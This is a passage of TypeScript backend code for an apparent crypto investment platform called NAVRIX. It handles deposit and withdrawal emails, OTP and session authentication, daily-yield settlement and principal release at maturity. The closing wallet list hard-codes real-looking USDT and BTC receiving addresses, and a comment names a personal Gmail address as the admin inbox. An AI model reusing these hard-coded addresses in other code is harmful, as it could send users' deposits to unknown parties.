      { label: 'Target Vault Plan', value: deposit.planCode || 'Available USDT Wallet' },
      { label: 'Receiving Address', value: deposit.receivingAddress, mono: true },
      ...(deposit.transactionHash
        ? [
            {
              label: 'Transaction Hash (BSC)',
              value: deposit.transactionHash,
              mono: true,
              accent: '#fcd34d',
            },
            {
              label: 'On-Chain Pre-Check',
              value:
                deposit.onChainValid === true
                  ? 'VALIDATED ON-CHAIN'
                  : 'QUEUED FOR MANUAL VERIFICATION',
              accent: deposit.onChainValid === true ? '#34d399' : '#f59e0b',
            },
          ]
        : []),
    ],
    ctaLabel: 'Review Deposit in Admin Console',
    ctaUrl: `${baseUrl}/admin/deposits`,
    footerNote: `Sent automatically to the NAVRIX Admin Operations Inbox (${DEFAULT_ADMIN_ALERT_EMAIL}).`,
  });

  await dispatchHtmlEmail({
    to: DEFAULT_ADMIN_ALERT_EMAIL,
    subject: isSubmitted
      ? `[NAVRIX Admin Action] Deposit Payment Submitted: ${deposit.depositUid} (${deposit.requestedAmount} ${deposit.token}) by ${user.name}`
      : `[NAVRIX Admin] New Deposit Request: ${deposit.depositUid} (${deposit.requestedAmount} ${deposit.token}) by ${user.name}`,
    html: adminHtml,
  });

  // 2. Also send confirmation receipt to the user when they submit payment proof
  if (isSubmitted) {
    const userHtml = renderInstitutionalEmail({
      badge: 'Deposit Under Review',
      badgeColor: '#f5b82e',
      title: `Deposit Payment Received for Review (${deposit.requestedAmount} ${deposit.token})`,
      subtitle: `Reference ${deposit.depositUid} · 12-Block BSC Verification Queue`,
      greeting: `Hello ${user.name || 'Investor'},`,
      introHtml:
        'Your BEP-20 USDT deposit transaction hash has been recorded and queued for treasury confirmation. Once verified, the funds will be atomically credited to your double-entry vault ledger.',
      rows: [
        { label: 'Deposit Reference', value: deposit.depositUid, mono: true, accent: '#f5b82e' },
        {
          label: 'Amount',
          value: `${deposit.requestedAmount} ${deposit.token}`,
          accent: '#34d399',
        },
        { label: 'Network', value: deposit.network },
        { label: 'Transaction Hash', value: deposit.transactionHash || '—', mono: true },
        { label: 'Current Status', value: 'UNDER_REVIEW', accent: '#f5b82e' },
      ],
      ctaLabel: 'Track Deposit Status',
      ctaUrl: `${baseUrl}/deposit`,
    });

    await dispatchHtmlEmail({
      to: user.email,
      subject: `[${BRAND_CONFIG.name}] Deposit ${deposit.depositUid} (${deposit.requestedAmount} ${deposit.token}) Submitted for Review`,
      html: userHtml,
    });
  }
}

async function sendAdminWithdrawalNotificationEmail(params: {
  user: {
    publicUid: string;
    name: string;
    email: string;
  };
  withdrawal: {
    withdrawalUid: string;
    amount: string;
    asset: string;
    network: string;
    destinationAddress: string;
    status: string;
  };
}): Promise<void> {
  const baseUrl = getPublicPortalBaseUrl();
  const { user, withdrawal } = params;

  // 1. Dispatch Admin Withdrawal Alert to cybercrimebimphal9@gmail.com
  const adminHtml = renderInstitutionalEmail({
    badge: 'Admin Action Required · Withdrawal Request',
    badgeColor: '#f59e0b',
    title: `New Withdrawal Request: ${withdrawal.amount} ${withdrawal.asset}`,
    subtitle: `Withdrawal Reference ${withdrawal.withdrawalUid} from ${user.name} (${user.publicUid})`,
    greeting: 'Hello Administrator,',
    introHtml: `Investor <strong>${escapeHtml(user.name)}</strong> (<code>${escapeHtml(user.publicUid)}</code>) has requested an outbound withdrawal of <strong>${escapeHtml(withdrawal.amount)} ${escapeHtml(withdrawal.asset)}</strong>. The funds have been atomically locked in escrow pending your authorization.`,
    rows: [
      {
        label: 'Withdrawal UID',
        value: withdrawal.withdrawalUid,
        mono: true,
        accent: '#f5b82e',
      },
      { label: 'Escrow Status', value: 'PENDING_REVIEW (Locked in Escrow)', accent: '#f59e0b' },
      {
        label: 'Requested Amount',
        value: `${withdrawal.amount} ${withdrawal.asset}`,
        accent: '#34d399',
      },
      { label: 'Network', value: withdrawal.network },
      {
        label: 'Destination Wallet Address',
        value: withdrawal.destinationAddress,
        mono: true,
        accent: '#fcd34d',
      },
      { label: 'Investor Name', value: user.name },
      { label: 'Investor UID', value: user.publicUid, mono: true },
      { label: 'Investor Email', value: user.email },
    ],
    ctaLabel: 'Authorize in Admin Withdrawals Queue',
    ctaUrl: `${baseUrl}/admin/withdrawals`,
    footerNote: `Sent automatically to the NAVRIX Admin Operations Inbox (${DEFAULT_ADMIN_ALERT_EMAIL}).`,
  });

  await dispatchHtmlEmail({
    to: DEFAULT_ADMIN_ALERT_EMAIL,
    subject: `[NAVRIX Admin Action] Withdrawal Request: ${withdrawal.withdrawalUid} (${withdrawal.amount} ${withdrawal.asset}) by ${user.name}`,
    html: adminHtml,
  });

  // 2. Dispatch Withdrawal Confirmation Receipt to User
  const userHtml = renderInstitutionalEmail({
    badge: 'Withdrawal Escrow Locked',
    badgeColor: '#38bdf8',
    title: `Withdrawal Request Received (${withdrawal.amount} ${withdrawal.asset})`,
    subtitle: `Reference ${withdrawal.withdrawalUid} · Outbound Settlement Queue`,
    greeting: `Hello ${user.name || 'Investor'},`,
    introHtml:
      'Your withdrawal request has been received and your USDT balance has been atomically locked in escrow for settlement review.',
    rows: [
      {
        label: 'Withdrawal Reference',
        value: withdrawal.withdrawalUid,
        mono: true,
        accent: '#f5b82e',
      },
      {
        label: 'Amount',
        value: `${withdrawal.amount} ${withdrawal.asset}`,
        accent: '#34d399',
      },
      { label: 'Network', value: withdrawal.network },
      { label: 'Destination Address', value: withdrawal.destinationAddress, mono: true },
      { label: 'Status', value: 'PENDING_REVIEW', accent: '#f5b82e' },
    ],
    ctaLabel: 'View Withdrawal History',
    ctaUrl: `${baseUrl}/withdraw`,
    footerNote:
      'If you did not authorize this withdrawal request, contact NAVRIX security immediately.',
  });

  await dispatchHtmlEmail({
    to: user.email,
    subject: `[${BRAND_CONFIG.name}] Withdrawal Request ${withdrawal.withdrawalUid} (${withdrawal.amount} ${withdrawal.asset}) Received`,
    html: userHtml,
  });
}

async function createAndSendUserOtp(params: {
  userId: string;
  email: string;
  name: string;
  tokenType: 'EMAIL_VERIFY_OTP' | 'PASSWORD_RESET_OTP' | 'LOGIN_OTP' | 'PAYOUT_WALLET_OTP';
  purpose: 'VERIFY_EMAIL' | 'RESET_PASSWORD' | 'LOGIN_OTP' | 'PAYOUT_WALLET';
  expiresMinutes: number;
}) {
  const otp = generateSixDigitOtp();
  const tokenHash = hashOtpForUser(params.userId, params.tokenType, otp);

  // Invalidate any unused older OTPs of same type for this user
  await prisma.authToken.updateMany({
    where: {
      userId: params.userId,
      tokenType: params.tokenType,
      usedAt: null,
    },
    data: { usedAt: new Date() },
  });

  await prisma.authToken.create({
    data: {
      userId: params.userId,
      tokenType: params.tokenType,
      tokenHash,
      expiresAt: new Date(Date.now() + params.expiresMinutes * 60_000),
    },
  });

  const delivery = await sendOtpEmail({
    to: params.email,
    name: params.name,
    otp,
    purpose: params.purpose,
    expiresMinutes: params.expiresMinutes,
  });

  return {
    otp,
    deliveredVia: delivery.deliveredVia,
    otpPreview:
      delivery.deliveredVia === 'DEV_PREVIEW' && process.env.NODE_ENV !== 'production'
        ? otp
        : undefined,
  };
}

// =============================================================================
// SESSION & AUTH MIDDLEWARE
// =============================================================================
const RECOVERY_ALLOWED_PATHS = new Set([
  '/account-deletion/status',
  '/account-deletion/restore',
  '/auth/logout',
  '/users/me',
]);

async function issueSessionAndSetCookie(
  res: Response,
  user: { id: string; publicUid: string; email: string; role: string },
  meta: { ipAddress?: string; userAgent?: string },
  existingFamilyId?: string,
  scope: 'FULL' | 'RECOVERY_ONLY' = 'FULL',
) {
  const accessToken = jwt.sign(
    { sub: user.id, email: user.email, role: user.role, uid: user.publicUid, scope },
    JWT_SECRET,
    { expiresIn: scope === 'RECOVERY_ONLY' ? '1h' : '2h' },
  );

  const rawRefreshToken = crypto.randomBytes(48).toString('hex');
  const refreshDays = Number(process.env.JWT_REFRESH_EXPIRES_DAYS || 7);

  await prisma.userSession.create({
    data: {
      userId: user.id,
      refreshTokenHash: hashToken(rawRefreshToken),
      familyId: existingFamilyId || crypto.randomUUID(),
      ipAddress: meta.ipAddress || null,
      userAgent: meta.userAgent ? meta.userAgent.slice(0, 500) : null,
      expiresAt: new Date(Date.now() + refreshDays * 86400_000),
    },
  });

  res.cookie('navrix_refresh_token', rawRefreshToken, {
    httpOnly: true,
    secure: process.env.NODE_ENV === 'production',
    sameSite: 'lax',
    path: '/',
    maxAge: refreshDays * 86400_000,
  });

  return { accessToken, refreshToken: rawRefreshToken };
}

export interface AuthenticatedRequest extends Request {
  user?: any;
  userId?: string;
}

export async function requireAuth(req: AuthenticatedRequest, res: Response, next: NextFunction) {
  const authHeader = req.headers.authorization;
  if (!authHeader || !authHeader.startsWith('Bearer ')) {
    return sendError(res, 'AUTH_REQUIRED', 'Authentication is required.', 401);
  }

  const token = authHeader.split(' ')[1];
  let payload: any;
  try {
    payload = jwt.verify(token, JWT_SECRET);
  } catch {
    return sendError(res, 'AUTH_EXPIRED', 'Session token is invalid or expired.', 401);
  }

  try {
    const user = await prisma.user.findUnique({
      where: { id: payload.sub },
      include: { complianceProfile: true },
    });
    if (!user) {
      return sendError(res, 'AUTH_INVALID', 'Account no longer exists.', 401);
    }
    if (user.status === UserStatus.SUSPENDED) {
      return sendError(
        res,
        'ACCOUNT_SUSPENDED',
        'Your account has been suspended. Contact support.',
        403,
      );
    }
    if (user.status === UserStatus.ADMIN_TERMINATED) {
      return sendError(
        res,
        'ACCOUNT_ADMIN_TERMINATED',
        'Your account access has been terminated by platform administration.',
        403,
      );
    }
    if (user.status === UserStatus.DELETED || user.status === UserStatus.DELETION_PROCESSING) {
      return sendError(
        res,
        'ACCOUNT_PERMANENTLY_CLOSED',
        'This account has been permanently closed.',
        403,
      );
    }

    const isRestrictedState =
      user.status === UserStatus.PENDING_DELETION ||
      user.status === UserStatus.AWAITING_SETTLEMENT ||
      payload.scope === 'RECOVERY_ONLY';

    if (isRestrictedState) {
      const normalizedPath = String(req.path || '').replace(/\/+$/, '') || '/';
      const isAllowed =
        RECOVERY_ALLOWED_PATHS.has(normalizedPath) &&
        !(normalizedPath === '/users/me' && req.method !== 'GET');
      if (!isAllowed) {
        return sendError(
          res,
          'ACCOUNT_PENDING_DELETION',
          'Your account is scheduled for deletion and dashboard actions are restricted. Restore your account or await settlement.',
          403,
        );
      }
    }

    req.user = user;
    req.userId = user.id;
    next();
  } catch (dbErr) {
    next(dbErr);
  }
}

export function requireAdmin(req: AuthenticatedRequest, res: Response, next: NextFunction) {
  if (!req.user || !isAdminRole(req.user.role)) {
    return sendError(res, 'FORBIDDEN', 'Administrative privileges are required.', 403);
  }
  next();
}

export function requireMasterAdmin(req: AuthenticatedRequest, res: Response, next: NextFunction) {
  if (
    !req.user ||
    (req.user.role !== UserRole.SUPER_ADMIN && req.user.role !== UserRole.MASTER_ADMIN)
  ) {
    return sendError(res, 'FORBIDDEN', 'Super Admin or Master Admin privileges are required.', 403);
  }
  next();
}

async function getRuntimeSettings() {
  const rows = await prisma.systemSetting.findMany();
  const map: Record<string, string> = {};
  for (const r of rows) {
    map[r.key] = r.value;
  }

  const mode =
    ((map.BLOCKCHAIN_MODE || process.env.BLOCKCHAIN_MODE) as BlockchainMode) || BlockchainMode.MOCK;
  const isMainnet = mode === BlockchainMode.MAINNET;

  return {
    blockchainMode: mode,
    blockchainNetwork: BlockchainNetwork.BNB_SMART_CHAIN,
    chainId: Number(
      map.CHAIN_ID ||
        (isMainnet ? BLOCKCHAIN_DEFAULTS.mainnetChainId : BLOCKCHAIN_DEFAULTS.testnetChainId),
    ),
    usdtContractAddress:
      map.USDT_CONTRACT_ADDRESS ||
      (isMainnet
        ? process.env.USDT_CONTRACT_ADDRESS || BLOCKCHAIN_DEFAULTS.mainnetUsdtContract
        : process.env.USDT_TESTNET_CONTRACT_ADDRESS || BLOCKCHAIN_DEFAULTS.testnetUsdtContract),
    receivingWalletAddress:
      map.RECEIVING_WALLET_ADDRESS ||
      process.env.RECEIVING_WALLET_ADDRESS ||
      BLOCKCHAIN_DEFAULTS.defaultReceivingAddress,
    requiredConfirmations: Number(
      map.REQUIRED_CONFIRMATIONS || process.env.REQUIRED_CONFIRMATIONS || 12,
    ),
    minDeposit: Number(map.MIN_DEPOSIT || process.env.MIN_DEPOSIT || 10),
    maxDeposit: Number(map.MAX_DEPOSIT || process.env.MAX_DEPOSIT || 100000),
    minWithdrawal: Number(map.MIN_WITHDRAWAL || process.env.MIN_WITHDRAWAL || 20),
    maxWithdrawal: Number(map.MAX_WITHDRAWAL || process.env.MAX_WITHDRAWAL || 50000),
    depositExpiryMinutes: Number(
      map.DEPOSIT_EXPIRY_MINUTES || process.env.DEPOSIT_EXPIRY_MINUTES || 120,
    ),
    reviewSlaHours: Number(map.REVIEW_SLA_HOURS || process.env.REVIEW_SLA_HOURS || 24),
    depositsEnabled: (map.DEPOSITS_ENABLED ?? 'true') === 'true',
    withdrawalsEnabled: (map.WITHDRAWALS_ENABLED ?? 'true') === 'true',
    maintenanceMode: (map.MAINTENANCE_MODE ?? 'false') === 'true',
    autoReleaseMaturedPrincipal: (map.AUTO_RELEASE_MATURED_PRINCIPAL ?? 'true') === 'true',
    ...parseWithdrawalFeeConfig(map),
  };
}

function toJsonSafe(value: unknown): Prisma.InputJsonValue {
  return JSON.parse(
    JSON.stringify(value, (_k, v) => (typeof v === 'bigint' ? v.toString() : v)),
  ) as Prisma.InputJsonValue;
}

async function recordAudit(
  params: {
    adminId?: string | null;
    actorRole?: string | null;
    action: string;
    targetType: string;
    targetId: string;
    oldValue?: unknown;
    newValue?: unknown;
    ipAddress?: string | null;
    userAgent?: string | null;
    requestId?: string | null;
  },
  tx?: PrismaTransactionClient,
) {
  const client = tx ?? prisma;
  return client.auditLog.create({
    data: {
      adminId: params.adminId ?? null,
      actorRole: params.actorRole ?? null,
      action: params.action,
      targetType: params.targetType,
      targetId: params.targetId,
      oldValue: params.oldValue !== undefined ? toJsonSafe(params.oldValue) : Prisma.JsonNull,
      newValue: params.newValue !== undefined ? toJsonSafe(params.newValue) : Prisma.JsonNull,
      ipAddress: params.ipAddress ?? null,
      userAgent: params.userAgent ? params.userAgent.slice(0, 500) : null,
      requestId: params.requestId ?? null,
    },
  });
}

async function notifyUser(
  params: {
    userId: string;
    eventType: string;
    title: string;
    message: string;
    metadata?: Record<string, unknown>;
  },
  tx?: PrismaTransactionClient,
) {
  const client = tx ?? prisma;
  return client.notification.create({
    data: {
      userId: params.userId,
      eventType: params.eventType,
      channel: 'IN_APP',
      title: params.title,
      message: params.message,
      metadata: params.metadata ? (params.metadata as Prisma.InputJsonValue) : Prisma.JsonNull,
    },
  });
}

async function lockUserWallet(tx: PrismaTransactionClient, userId: string, asset = 'USDT') {
  let wallet = await tx.wallet.findUnique({
    where: { userId_asset: { userId, asset } },
  });
  if (!wallet) {
    wallet = await tx.wallet.create({
      data: {
        userId,
        asset,
        availableBalance: new Prisma.Decimal(0),
        availableProfit: new Prisma.Decimal(0),
        lockedBalance: new Prisma.Decimal(0),
        lockedProfit: new Prisma.Decimal(0),
        investedBalance: new Prisma.Decimal(0),
        pendingWithdrawal: new Prisma.Decimal(0),
      },
    });
  }
  if (typeof (tx as { $queryRaw?: unknown }).$queryRaw === 'function') {
    await tx.$queryRaw`SELECT id FROM wallets WHERE id = ${wallet.id} FOR UPDATE`;
  }
  return tx.wallet.findUniqueOrThrow({ where: { id: wallet.id } });
}

function getYieldEngineCallbacks(): YieldEngineCallbacks {
  return {
    nextReadableUid,
    lockUserWallet,
    recordAudit,
    notifyUser,
    sendYieldEmail: sendYieldNotificationEmail,
  };
}

/**
 * Releases a single MATURED (or newly matured ACTIVE) investment's locked principal
 * back to the user's Available Principal balance after ensuring due daily yield schedules
 * are settled and reconciling any negative profit-adjustment carry cleanly.
 */
async function releaseInvestmentPrincipalInternal(
  investmentId: string,
  options: { adminId?: string | null; actorRole?: string | null; reason?: string } = {},
) {
  // Settle any remaining eligible prior-weekday daily yield rows BEFORE releasing maturity principal
  const tz = getConfiguredBusinessTimezone();
  const invCheck = await prisma.investment.findUnique({
    where: { id: investmentId },
    select: {
      id: true,
      status: true,
      maturityDate: true,
      yieldSchedule: true,
      termsSnapshot: true,
      plan: { select: { yieldSchedule: true } },
    },
  });
  if (
    invCheck &&
    (invCheck.status === InvestmentStatus.MATURED || invCheck.maturityDate <= new Date())
  ) {
    const mode = normalizeYieldScheduleMode(
      invCheck.yieldSchedule ??
        (invCheck.termsSnapshot as Record<string, unknown> | null)?.yieldSchedule ??
        invCheck.plan?.yieldSchedule,
    );
    const duePending = await prisma.investmentDailySchedule.findMany({
      where: {
        investmentId: invCheck.id,
        status: { in: ['PENDING', 'FAILED'] },
        scheduledDate: { lte: new Date() },
      },
      orderBy: { dayNumber: 'asc' },
      select: { id: true, scheduledDate: true },
    });
    const cb = getYieldEngineCallbacks();
    for (const s of duePending) {
      if (!isEligibleYieldDay(s.scheduledDate, mode, tz)) continue;
      await settleScheduleItemInternal(prisma, s.id, cb, {
        allowWeekdayCatchupForMaturity: true,
      }).catch(() => undefined);
    }
  }

  let maturityEmailParams: Parameters<typeof sendMaturitySettlementEmail>[0] | null = null;

  const txResult = await prisma.$transaction(async (tx) => {
    await tx.$queryRaw`SELECT id FROM investments WHERE id = ${investmentId} FOR UPDATE`;
    const inv = await tx.investment.findUnique({
      where: { id: investmentId },
      include: { user: { select: { email: true, name: true } } },
    });
    if (!inv) {
      throw new ApiError('INVESTMENT_NOT_FOUND', 'Investment record not found.', 404);
    }
    if (inv.principalReleasedAt || inv.status === InvestmentStatus.COMPLETED) {
      return { alreadyReleased: true, investment: inv };
    }
    const now = new Date();
    if (inv.status !== InvestmentStatus.MATURED && inv.maturityDate > now) {
      throw new ApiError(
        'INVESTMENT_NOT_MATURED',
        `Investment ${inv.investmentUid} has not reached its maturity date (${inv.maturityDate.toISOString()}).`,
        409,
      );
    }

    const wallet = await lockUserWallet(tx, inv.userId, inv.asset || 'USDT');
    const principal = inv.principalAmount;
    const totalEquity = wallet.availableBalance
      .plus(wallet.lockedBalance)
      .plus(wallet.investedBalance);

    const creditIdemKey = `maturity:release:credit:${inv.id}`;
    const existingCredit = await tx.ledgerEntry.findUnique({
      where: { idempotencyKey: creditIdemKey },
    });
    if (existingCredit) {
      const updated = await tx.investment.update({
        where: { id: inv.id },
        data: {
          status: InvestmentStatus.COMPLETED,
          maturedAt: inv.maturedAt || now,
          maturitySettledAt: inv.maturitySettledAt || now,
          principalReleasedAt: inv.principalReleasedAt || now,
          principalReleaseLedgerId: inv.principalReleaseLedgerId || existingCredit.ledgerUid,
        },
      });
      return { alreadyReleased: true, investment: updated };
    }

    const debitUid = await nextReadableUid(tx, 'LED', true);
    await tx.ledgerEntry.create({
      data: {
        ledgerUid: debitUid,
        userId: inv.userId,
        walletId: wallet.id,
        transactionType: LedgerTransactionType.PRINCIPAL_RELEASE,
        direction: LedgerDirection.DEBIT,
        asset: inv.asset || 'USDT',
        amount: principal,
        balanceBefore: totalEquity,
        balanceAfter: totalEquity.minus(principal),
        referenceType: 'INVESTMENT_VAULT',
        referenceId: inv.investmentUid,
        idempotencyKey: `maturity:release:debit:${inv.id}`,
        description: `Unlocked matured capital from ${inv.investmentUid}`,
        createdById: options.adminId || null,
      },
    });

    const creditUid = await nextReadableUid(tx, 'LED', true);
    const creditEntry = await tx.ledgerEntry.create({
      data: {
        ledgerUid: creditUid,
        userId: inv.userId,
        walletId: wallet.id,
        transactionType: LedgerTransactionType.PRINCIPAL_RELEASE,
        direction: LedgerDirection.CREDIT,
        asset: inv.asset || 'USDT',
        amount: principal,
        balanceBefore: totalEquity.minus(principal),
        balanceAfter: totalEquity,
        referenceType: 'INVESTMENT',
        referenceId: inv.investmentUid,
        idempotencyKey: creditIdemKey,
        description: `Released matured principal (+${principal.toFixed(2)} USDT) to Available Balance`,
        createdById: options.adminId || null,
      },
    });

    let availAfterRelease = wallet.availableBalance.plus(principal);
    let carryRemaining = new Prisma.Decimal(wallet.profitAdjustmentCarry ?? 0);

    // Reconcile any unabsorbed negative adjustment deficit against released balance at maturity
    if (carryRemaining.lt(0)) {
      const deficitAbs = carryRemaining.abs();
      const reconcileAmt = Prisma.Decimal.min(availAfterRelease, deficitAbs);
      if (reconcileAmt.gt(0)) {
        const adjUid = await nextReadableUid(tx, 'LED', true);
        await tx.ledgerEntry.create({
          data: {
            ledgerUid: adjUid,
            userId: inv.userId,
            walletId: wallet.id,
            transactionType: LedgerTransactionType.ADJUSTMENT,
            direction: LedgerDirection.DEBIT,
            asset: inv.asset || 'USDT',
            amount: reconcileAmt,
            balanceBefore: totalEquity,
            balanceAfter: totalEquity.minus(reconcileAmt),
            referenceType: 'INVESTMENT',
            referenceId: inv.investmentUid,
            idempotencyKey: `maturity:carry:${inv.id}`,
            description: `Final maturity settlement reconciliation for prior negative adjustment shortfall (-${reconcileAmt.toFixed(2)} USDT)`,
            createdById: options.adminId || null,
          },
        });
        availAfterRelease = availAfterRelease.minus(reconcileAmt);
        carryRemaining = carryRemaining.plus(reconcileAmt);
      }
    }

    const nextInvested = Prisma.Decimal.max(
      new Prisma.Decimal(0),
      wallet.investedBalance.minus(principal),
    );
    await tx.wallet.update({
      where: { id: wallet.id },
      data: {
        investedBalance: nextInvested,
        availableBalance: availAfterRelease,
        profitAdjustmentCarry: carryRemaining,
        version: { increment: 1 },
      },
    });

    const settledEarningsVal =
      Number(inv.accruedYieldNet || 0) !== 0
        ? new Prisma.Decimal(inv.accruedYieldNet)
        : new Prisma.Decimal(inv.interestAmount || 0);

    const updatedInv = await tx.investment.update({
      where: { id: inv.id },
      data: {
        status: InvestmentStatus.COMPLETED,
        maturedAt: inv.maturedAt || now,
        maturitySettledAt: now,
        principalReleasedAt: now,
        principalReleaseLedgerId: creditUid,
        nextYieldAt: null,
      },
    });

    await recordAudit(
      {
        adminId: options.adminId || null,
        actorRole: options.actorRole || 'SYSTEM',
        action: AuditAction.INVESTMENT_MATURITY_SETTLED,
        targetType: 'INVESTMENT',
        targetId: inv.investmentUid,
        oldValue: { status: inv.status },
        newValue: {
          status: InvestmentStatus.COMPLETED,
          principalReleased: principal.toFixed(2),
          settledEarnings: settledEarningsVal.toFixed(2),
          ledgerUid: creditUid,
          reason: options.reason || 'Maturity reached & settled',
        },
      },
      tx,
    );

    await notifyUser(
      {
        userId: inv.userId,
        eventType: NotificationEventType.INVESTMENT_MATURITY_SETTLED,
        title: 'Investment Matured — Settlement Completed',
        message: `Your investment ${inv.investmentUid} has completed maturity. ${principal.toFixed(2)} USDT capital unlocked to Available Balance (total settled yield: ${settledEarningsVal.toFixed(2)} USDT).`,
        metadata: { investmentUid: inv.investmentUid, ledgerUid: creditUid },
      },
      tx,
    );

    if (inv.user?.email) {
      maturityEmailParams = {
        to: inv.user.email,
        name: inv.user.name || 'Investor',
        investmentUid: inv.investmentUid,
        principalReleased: principal.toFixed(2),
        totalSettledEarnings: settledEarningsVal.toFixed(2),
        ledgerUid: creditUid,
      };
    }

    return { alreadyReleased: false, investment: updatedInv, ledgerEntry: creditEntry };
  });

  if (maturityEmailParams) {
    sendMaturitySettlementEmail(maturityEmailParams).catch(() => undefined);
  }
  if (!txResult.alreadyReleased && txResult.investment?.userId) {
    invalidateUserPortfolioCache(txResult.investment.userId);
  }

  return txResult;
}

/**
 * Idempotent UTC scheduler / lazy processor for investments whose maturityDate <= now.
 */
let maturityCheckInFlight = false;
async function processDueInvestmentMaturities(userIdFilter?: string) {
  if (maturityCheckInFlight && !userIdFilter) {
    return {
      processedCount: 0,
      maturedCount: 0,
      releasedCount: 0,
      skippedCount: 0,
      failedCount: 0,
    };
  }
  if (!userIdFilter) maturityCheckInFlight = true;
  try {
    const now = new Date();
    const dueActive = await prisma.investment.findMany({
      where: {
        OR: [
          { status: InvestmentStatus.ACTIVE, maturityDate: { lte: now } },
          { status: InvestmentStatus.MATURED, principalReleasedAt: null },
        ],
        ...(userIdFilter ? { userId: userIdFilter } : {}),
      },
      select: { id: true, investmentUid: true, userId: true, principalAmount: true },
      take: 50,
    });

    const runtime = dueActive.length > 0 ? await getRuntimeSettings() : null;
    let maturedCount = 0;
    let releasedCount = 0;
    let skippedCount = 0;
    let failedCount = 0;

    for (const item of dueActive) {
      try {
        if (runtime?.autoReleaseMaturedPrincipal) {
          const res = await releaseInvestmentPrincipalInternal(item.id, {
            reason: 'Automatic UTC Maturity Principal Release',
          });
          if (!res.alreadyReleased) {
            maturedCount += 1;
            releasedCount += 1;
          } else {
            skippedCount += 1;
          }
        } else {
          let didMature = false;
          await prisma.$transaction(async (tx) => {
            await tx.$queryRaw`SELECT id FROM investments WHERE id = ${item.id} FOR UPDATE`;
            const fresh = await tx.investment.findUnique({ where: { id: item.id } });
            if (fresh && fresh.status === InvestmentStatus.ACTIVE && fresh.maturityDate <= now) {
              await tx.investment.update({
                where: { id: item.id },
                data: { status: InvestmentStatus.MATURED, maturedAt: now },
              });
              await recordAudit(
                {
                  actorRole: 'SYSTEM',
                  action: AuditAction.INVESTMENT_MATURED,
                  targetType: 'INVESTMENT',
                  targetId: item.investmentUid,
                  oldValue: { status: 'ACTIVE' },
                  newValue: { status: 'MATURED' },
                },
                tx,
              );
              await notifyUser(
                {
                  userId: item.userId,
                  eventType: NotificationEventType.INVESTMENT_MATURED,
                  title: 'Investment Reached Maturity',
                  message: `Your investment ${item.investmentUid} has reached its maturity date and is awaiting principal release.`,
                  metadata: { investmentUid: item.investmentUid },
                },
                tx,
              );
              didMature = true;
            }
          });
          if (didMature) maturedCount += 1;
          else skippedCount += 1;
        }
      } catch (err) {
        failedCount += 1;
        console.warn(`[Maturity Processor] Failed on ${item.investmentUid}:`, err);
      }
    }

    return {
      processedCount: dueActive.length,
      maturedCount,
      releasedCount,
      skippedCount,
      failedCount,
    };
  } finally {
    if (!userIdFilter) maturityCheckInFlight = false;
  }
}

const USER_SWEEP_COOLDOWN_MS = 30_000;
const recentUserSweepAt = new Map<string, number>();

async function ensureRecentUserSweep(userId: string) {
  const nowMs = Date.now();
  const prev = recentUserSweepAt.get(userId) || 0;
  if (nowMs - prev < USER_SWEEP_COOLDOWN_MS) {
    return;
  }
  recentUserSweepAt.set(userId, nowMs);
  if (recentUserSweepAt.size > 2000) {
    const oldest = recentUserSweepAt.keys().next().value;
    if (oldest) recentUserSweepAt.delete(oldest);
  }
  const cb = getYieldEngineCallbacks();
  await runAutomatedYieldSweep(prisma, cb, {
    triggerType: 'SWEEP_60S',
    userIdFilter: userId,
    processMaturities: () => processDueInvestmentMaturities(userId),
  }).catch(() => undefined);
}

async function verifyDepositOnChain(params: {
  depositId: string;
  transactionHash: string;
  expectedAmount: string;
  expectedReceivingAddress: string;
}) {
  const runtime = await getRuntimeSettings();
  const suite = createBlockchainSuite({
    mode: runtime.blockchainMode,
    chainId: runtime.chainId,
    usdtContractAddress: runtime.usdtContractAddress,
    receivingWalletAddress: runtime.receivingWalletAddress,
    requiredConfirmations: runtime.requiredConfirmations,
  });

  return suite.verificationService.verifyDepositTransaction({
    transactionHash: params.transactionHash,
    expectedReceivingAddress: params.expectedReceivingAddress,
    expectedTokenContract: runtime.usdtContractAddress,
    expectedNetwork: BlockchainNetwork.BNB_SMART_CHAIN,
    expectedAmount: params.expectedAmount,
    requiredConfirmations: runtime.requiredConfirmations,
    isAlreadyUsed: async (normalizedHash: string) => {
      const [existingSub, existingChainTx] = await Promise.all([
        prisma.paymentSubmission.findUnique({
          where: { transactionHash: normalizedHash },
          select: { depositId: true },
        }),
        prisma.blockchainTransaction.findUnique({
          where: { transactionHash: normalizedHash },
          select: { depositId: true, withdrawalId: true },
        }),
      ]);
      if (existingSub && existingSub.depositId !== params.depositId) return true;
      if (
        existingChainTx &&
        (existingChainTx.withdrawalId !== null ||
          (existingChainTx.depositId !== null && existingChainTx.depositId !== params.depositId))
      ) {
        return true;
      }
      return false;
    },
  });
}

export type PlatformWalletConfig = PlatformNetworkWalletConfig;

export interface MarketSymbolConfig {
  symbol: string;
  name: string;
  baseAsset: string;
  quoteAsset: string;
  stream: string;
  isActive: boolean;
  displayOrder: number;
}

const DEFAULT_PLATFORM_WALLETS: PlatformWalletConfig[] = [
  {
    id: 'wallet-usdt-bep20',
    name: 'USDT (BNB Smart Chain)',
    symbol: 'USDT',
    network: 'BEP20',
    walletAddress: '0x98386622d3937c0A3582E07aEc06041C3fb7b521',
    paymentInstructions:
      'Transfer BEP-20 USDT over BNB Smart Chain (BSC). Funds are automatically detected and credited after network confirmations.',
    minDeposit: 10,
    maxDeposit: 100000,
    isActive: true,
    isDefault: true,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  },
  {
    id: 'wallet-usdt-trc20',
    name: 'USDT (TRON Network)',
    symbol: 'USDT',
    network: 'TRC20',
    walletAddress: 'TXj9L2k4hBq3vN7m8ZpYxR1sW5vF6gH8jK',
    paymentInstructions:
      'Send TRC-20 USDT strictly via the TRON network. Low network gas fees with rapid settlement.',
    minDeposit: 10,
    maxDeposit: 100000,
    isActive: true,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  },
  {
    id: 'wallet-usdt-erc20',
    name: 'USDT (Ethereum Mainnet)',
    symbol: 'USDT',
    network: 'ERC20',
    walletAddress: '0x71C836e4b3708D59F0469611D30eE2090F8e312A',
    paymentInstructions:
      'Send USDT via Ethereum ERC-20 standard. Ensure adequate ETH is reserved in your outbound wallet for gas fees.',
    minDeposit: 50,
    maxDeposit: 100000,
    isActive: true,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  },
  {
    id: 'wallet-btc',
    name: 'Bitcoin (BTC Native)',
    symbol: 'BTC',
    network: 'BTC',
    walletAddress: 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq',
